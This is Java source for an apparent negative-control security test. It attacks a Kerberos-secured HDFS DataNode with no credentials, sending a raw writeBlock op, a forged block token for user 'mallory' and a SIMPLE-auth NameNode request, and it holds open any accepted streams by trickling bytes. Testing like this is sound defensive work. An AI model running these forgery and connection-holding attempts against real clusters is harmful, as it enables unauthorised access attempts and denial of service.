// C5 Kerberos arm (A7, 2026-12-09), attacker of arm K-NOCRED (negative): a peer with NO principal, NO ticket, NO keytab,
// NO krb5 configuration and NO block token tries the C5 trigger on the Kerberos DataNode's transfer port 9866.
// Run under `env -i PATH=/usr/bin:/bin`; classpath = a directory holding only NoCred*.class + the distribution's
// share/hadoop jars (public code, no configuration directory). Its only input from the cluster is the block-pool id, read by
// run.sh with an anonymous `curl -sk` of the NameNode's HTTPS /jmx (no SPNEGO on /jmx; kit README) and passed as --bpid.
//   (a) PLAIN  x na: raw TCP, stage 2's writeBlock op (Sender.writeBlock, PIPELINE_SETUP_CREATE, invented block id under the
//                    real bpid, EMPTY block token) immediately followed by the 6-byte packet prefix declaring L = 16 MiB,
//                    i.e. stage 2's T stream with no SASL handshake. Expected: the DataNode reads the first 4 bytes as the
//                    SASL magic, logs "Failed to read expected SASL data transfer protection handshake" and closes.
//   (b) EMPTY  x nb: the stock client's SASL data-transfer handshake (SaslDataTransferClient.getSaslStreams, called by
//                    reflection: the public socketSend first asks UserGroupInformation whether security is on, which needs a
//                    Kerberos realm configuration this attacker does not have; the handshake bytes are the stock client's)
//                    with an EMPTY block token (no identifier, no password). (Pilot: the DataNode sends its step-1
//                    challenge, the stock client's DIGEST-MD5 cannot answer it with an empty token (IllegalArgumentException)
//                    and closes; the DataNode logs EOF in step 2. No op is ever sent.)
//       FORGED x nb: the same with a forged token: a BlockTokenIdentifier(user "mallory", the real bpid, an invented block id,
//                    WRITE) with a random key id, expiry +10 h, and a random 20-byte password (the attacker has no block key).
//                    Expected for both: the handshake is refused (no SASL success), nothing reaches writeBlock.
//       If a handshake ever succeeds, the stream goes on exactly like a K-ANY stream: writeBlock, connect-ack, 6-byte prefix
//       declaring L, then 1 byte every --trickle s until the hold ends (so a held buffer would show in the live dump).
//   (c) NN     x 1 : (supporting) ClientProtocol mkdirs over SIMPLE auth claiming user "mallory" -> expected refusal
//                    "SIMPLE authentication is not enabled" (without a principal there is no way to ask for a block token).
// Then holds --hold s (trickling any stream still open), logs hold_end, closes everything and exits.
// Usage: java NoCred --host H --port 9866 --nn hdfs://H:8020 --bpid BP-... [--na 8 --nb 8 --len 16777216 --gap 0.25
//        --trickle 20 --hold 60] --log nocred.jsonl
import java.io.*;
import java.lang.reflect.Method;
import java.net.*;
import java.nio.ByteBuffer;
import java.security.SecureRandom;
import java.security.PrivilegedExceptionAction;
import java.util.*;
import java.util.concurrent.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.fs.FileSystem;
import org.apache.hadoop.fs.Path;
import org.apache.hadoop.fs.StorageType;
import org.apache.hadoop.hdfs.protocol.*;
import org.apache.hadoop.hdfs.protocol.datatransfer.*;
import org.apache.hadoop.hdfs.protocol.datatransfer.sasl.*;
import org.apache.hadoop.hdfs.protocol.proto.DataTransferProtos.BlockOpResponseProto;
import org.apache.hadoop.hdfs.protocolPB.PBHelperClient;
import org.apache.hadoop.hdfs.security.token.block.BlockTokenIdentifier;
import org.apache.hadoop.hdfs.server.datanode.CachingStrategy;
import org.apache.hadoop.io.Text;
import org.apache.hadoop.security.UserGroupInformation;
import org.apache.hadoop.security.token.Token;
import org.apache.hadoop.util.DataChecksum;

public class NoCred {
  static PrintWriter LOG;
  static synchronized void log(String json) { LOG.println(json); LOG.flush(); }
  static double now() { return System.currentTimeMillis() / 1000.0; }
  static String q(String s) { return "\"" + String.valueOf(s).replace("\\", "\\\\").replace("\"", "'").replace("\n", " ") + "\""; }
  static final SecureRandom RND = new SecureRandom();
  static class Conn { int i; String kind; Socket s; OutputStream out; volatile boolean closed; volatile double closeT; double t0; }
  static final List<Conn> held = Collections.synchronizedList(new ArrayList<>());
  static volatile boolean closing = false;
  static String host, bpid; static int port; static long len;
  static SaslDataTransferClient SASL; static Method GET_SASL_STREAMS;

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int k = 0; k + 1 < a.length; k += 2) o.put(a[k].replaceFirst("^--", ""), a[k + 1]);
    host = o.get("host"); port = Integer.parseInt(o.getOrDefault("port", "9866")); bpid = o.get("bpid");
    String nn = o.get("nn");
    int na = Integer.parseInt(o.getOrDefault("na", "8")), nb = Integer.parseInt(o.getOrDefault("nb", "8"));
    len = Long.parseLong(o.getOrDefault("len", "16777216"));
    double gap = Double.parseDouble(o.getOrDefault("gap", "0.25"));
    int trickle = Integer.parseInt(o.getOrDefault("trickle", "20")), hold = Integer.parseInt(o.getOrDefault("hold", "60"));
    LOG = new PrintWriter(new FileWriter(o.get("log"), true));
    Map<String, String> env = System.getenv();
    log("{\"ev\":\"start\",\"t\":" + now() + ",\"host\":" + q(host) + ",\"port\":" + port + ",\"bpid\":" + q(bpid) + ",\"na\":" + na
        + ",\"nb\":" + nb + ",\"len\":" + len + ",\"env_names\":" + q(String.valueOf(new TreeSet<>(env.keySet())))
        + ",\"krb5_conf_prop\":" + q(System.getProperty("java.security.krb5.conf")) + "}");
    // stock SASL client, configured only with the public protection level (no Kerberos settings at all)
    Configuration conf = new Configuration(false);
    conf.set("dfs.data.transfer.protection", "authentication");
    SASL = new SaslDataTransferClient(conf, DataTransferSaslUtil.getSaslPropertiesResolver(conf),
        TrustedChannelResolver.getInstance(conf));
    GET_SASL_STREAMS = SaslDataTransferClient.class.getDeclaredMethod("getSaslStreams", InetAddress.class,
        OutputStream.class, InputStream.class, Token.class, javax.crypto.SecretKey.class);
    GET_SASL_STREAMS.setAccessible(true);
    ScheduledExecutorService ses = Executors.newScheduledThreadPool(1);
    if (trickle > 0) ses.scheduleAtFixedRate(() -> {
      int ok = 0, fail = 0;
      Conn[] arr; synchronized (held) { arr = held.toArray(new Conn[0]); }
      for (Conn c : arr) {
        if (c.closed) continue;
        try { c.out.write(0); c.out.flush(); ok++; } catch (IOException e) { fail++; markClosed(c, "write:" + e.getClass().getSimpleName()); }
      }
      log("{\"ev\":\"trickle\",\"t\":" + now() + ",\"ok\":" + ok + ",\"fail\":" + fail + "}");
    }, trickle, trickle, TimeUnit.SECONDS);

    int i = 0;
    for (int j = 0; j < na; j++) { attempt(++i, "plain"); Thread.sleep((long) (gap * 1000)); }
    for (int j = 0; j < nb; j++) { attempt(++i, "empty"); Thread.sleep((long) (gap * 1000)); }
    for (int j = 0; j < nb; j++) { attempt(++i, "forged"); Thread.sleep((long) (gap * 1000)); }
    Thread.sleep(2000);
    log("{\"ev\":\"attempts_end\",\"t\":" + now() + ",\"attempts\":" + i + ",\"open\":" + openCount() + "}");
    // (c) supporting: the NameNode refuses a caller without a Kerberos principal (no block token can be had)
    try {
      Configuration cc = new Configuration(false);
      cc.set("fs.defaultFS", nn); cc.set("hadoop.security.authentication", "simple");
      cc.set("ipc.client.connect.max.retries", "0");
      UserGroupInformation.setConfiguration(cc);
      UserGroupInformation u = UserGroupInformation.createRemoteUser("mallory");
      double t0 = now();
      String r = u.doAs((PrivilegedExceptionAction<String>) () -> {
        try (FileSystem fs = FileSystem.newInstance(URI.create(nn), cc)) {
          return "mkdirs=" + fs.mkdirs(new Path("/tmp/c5-nocred"));
        } catch (Exception e) { return "refused " + e; }
      });
      log("{\"ev\":\"nn\",\"t\":" + t0 + ",\"secs\":" + (now() - t0) + ",\"result\":" + q(r.length() > 400 ? r.substring(0, 400) : r) + "}");
    } catch (Throwable e) { log("{\"ev\":\"nn\",\"t\":" + now() + ",\"result\":" + q("client error " + e) + "}"); }
    log("{\"ev\":\"hold_start\",\"t\":" + now() + ",\"open\":" + openCount() + "}");
    Thread.sleep(hold * 1000L);
    log("{\"ev\":\"hold_end\",\"t\":" + now() + ",\"open\":" + openCount() + "}");
    closing = true; ses.shutdownNow();
    Conn[] arr; synchronized (held) { arr = held.toArray(new Conn[0]); }
    int openEnd = openCount();
    for (Conn c : arr) try { c.s.close(); } catch (IOException e) { }
    log("{\"ev\":\"end\",\"t\":" + now() + "}");
    System.out.println("attempts=" + i + " held_list=" + arr.length + " open_at_hold_end=" + openEnd);
    System.exit(0);
  }

  static int openCount() { int c = 0; synchronized (held) { for (Conn x : held) if (!x.closed) c++; } return c; }

  static void markClosed(Conn c, String how) {
    synchronized (c) { if (c.closed) return; c.closed = true; c.closeT = now(); }
    if (closing) return;
    log("{\"ev\":\"server_close\",\"t\":" + c.closeT + ",\"i\":" + c.i + ",\"kind\":" + q(c.kind) + ",\"port\":" + c.s.getLocalPort()
        + ",\"after_s\":" + String.format("%.3f", c.closeT - c.t0) + ",\"how\":" + q(how) + "}");
  }

  static void sendWriteAndPrefix(OutputStream os, Token<BlockTokenIdentifier> opTok, long blk) throws IOException {
    DataOutputStream out = new DataOutputStream(new BufferedOutputStream(os, 512));
    new Sender(out).writeBlock(new ExtendedBlock(bpid, blk, 33554432L, 1001L), StorageType.DEFAULT, opTok, "nocred",
        new DatanodeInfo[0], new StorageType[0], null, BlockConstructionStage.PIPELINE_SETUP_CREATE, 1, 0, 0, 0,
        DataChecksum.newDataChecksum(DataChecksum.Type.CRC32C, 512), CachingStrategy.newDefaultStrategy(),
        false, false, new boolean[0], null, new String[0]);
    out.flush();
  }

  static void prefix(OutputStream os) throws IOException {
    ByteBuffer pre = ByteBuffer.allocate(6);
    pre.putInt((int) (len - 25)); pre.putShort((short) 25);
    os.write(pre.array()); os.flush();
  }

  static void attempt(int i, String kind) {
    Conn c = new Conn(); c.i = i; c.kind = kind;
    long blk = 1L << 40 | (RND.nextInt() & 0x7fffffffL);
    c.t0 = now();
    String stage = "connect";
    try {
      Socket s = new Socket(); c.s = s;
      s.connect(new InetSocketAddress(host, port), 10000);
      s.setTcpNoDelay(true); s.setSoTimeout(30000);
      OutputStream out = s.getOutputStream(); InputStream in = s.getInputStream();
      double tc = now();
      if (kind.equals("plain")) {
        stage = "write";
        sendWriteAndPrefix(out, new Token<BlockTokenIdentifier>(), blk);
        prefix(out);
        log("{\"ev\":\"open\",\"t\":" + c.t0 + ",\"i\":" + i + ",\"kind\":" + q(kind) + ",\"port\":" + s.getLocalPort()
            + ",\"blk\":" + blk + ",\"connect_s\":" + String.format("%.3f", tc - c.t0) + ",\"sent\":\"writeBlock+prefix\"}");
        c.out = out; held.add(c); startReader(c, in);
        return;
      }
      Token<BlockTokenIdentifier> tok;
      String tokInfo;
      if (kind.equals("empty")) { tok = new Token<>(); tokInfo = "empty"; }
      else {
        int keyId = RND.nextInt();
        BlockTokenIdentifier id = new BlockTokenIdentifier("mallory", bpid, blk,
            EnumSet.of(BlockTokenIdentifier.AccessMode.WRITE), new StorageType[0], new String[0], false);
        id.setExpiryDate(System.currentTimeMillis() + 36000000L);
        id.setKeyId(keyId);
        byte[] pw = new byte[20]; RND.nextBytes(pw);
        tok = new Token<>(id.getBytes(), pw, new Text("HDFS_BLOCK_TOKEN"), new Text(""));
        tokInfo = "forged user=mallory keyId=" + keyId + " blk=" + blk;
      }
      log("{\"ev\":\"open\",\"t\":" + c.t0 + ",\"i\":" + i + ",\"kind\":" + q(kind) + ",\"port\":" + s.getLocalPort()
          + ",\"blk\":" + blk + ",\"connect_s\":" + String.format("%.3f", tc - c.t0) + ",\"token\":" + q(tokInfo) + "}");
      stage = "sasl";
      IOStreamPair p;
      try {
        p = (IOStreamPair) GET_SASL_STREAMS.invoke(SASL, s.getInetAddress(), out, in, tok, null);
      } catch (java.lang.reflect.InvocationTargetException ite) {
        Throwable e = ite.getCause();
        log("{\"ev\":\"sasl_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"kind\":" + q(kind) + ",\"port\":" + s.getLocalPort()
            + ",\"after_s\":" + String.format("%.3f", now() - c.t0) + ",\"err\":" + q(String.valueOf(e)) + "}");
        c.closed = true; try { s.close(); } catch (IOException e2) { }
        return;
      }
      log("{\"ev\":\"sasl_ok\",\"t\":" + now() + ",\"i\":" + i + ",\"kind\":" + q(kind) + ",\"port\":" + s.getLocalPort() + "}");
      stage = "op";
      sendWriteAndPrefix(p.out, tok, blk);
      String ack;
      try { ack = BlockOpResponseProto.parseFrom(PBHelperClient.vintPrefixed(p.in)).getStatus().name(); }
      catch (IOException e) { ack = "NO-ACK " + e; }
      log("{\"ev\":\"ack\",\"t\":" + now() + ",\"i\":" + i + ",\"status\":" + q(ack) + "}");
      if (ack.equals("SUCCESS")) {
        prefix(p.out);
        log("{\"ev\":\"prefix_sent\",\"t\":" + now() + ",\"i\":" + i + "}");
        s.setSoTimeout(0); c.out = p.out; held.add(c); startReader(c, p.in);
      } else { c.closed = true; s.close(); }
    } catch (Throwable e) {
      log("{\"ev\":\"attempt_error\",\"t\":" + now() + ",\"i\":" + i + ",\"kind\":" + q(kind) + ",\"stage\":" + q(stage)
          + ",\"after_s\":" + String.format("%.3f", now() - c.t0) + ",\"err\":" + q(String.valueOf(e)) + "}");
      c.closed = true;
      if (c.s != null) try { c.s.close(); } catch (IOException e2) { }
    }
  }

  static void startReader(Conn c, InputStream in) {
    Thread r = new Thread(() -> {
      byte[] b = new byte[64];
      try {
        while (true) {
          int n = in.read(b);
          if (n < 0) { markClosed(c, "eof"); return; }
          log("{\"ev\":\"bytes_from_server\",\"t\":" + now() + ",\"i\":" + c.i + ",\"n\":" + n + "}");
        }
      } catch (SocketTimeoutException e) {
        try { c.s.setSoTimeout(0); } catch (IOException e2) { }
        log("{\"ev\":\"still_open_30s\",\"t\":" + now() + ",\"i\":" + c.i + "}");
        try { while (true) { int n = in.read(b); if (n < 0) { markClosed(c, "eof"); return; } } }
        catch (IOException e3) { markClosed(c, "read:" + e3.getClass().getSimpleName()); }
      } catch (IOException e) { markClosed(c, "read:" + e.getClass().getSimpleName() + ":" + e.getMessage()); }
    }, "reader-" + c.i);
    r.setDaemon(true); r.start();
  }
}
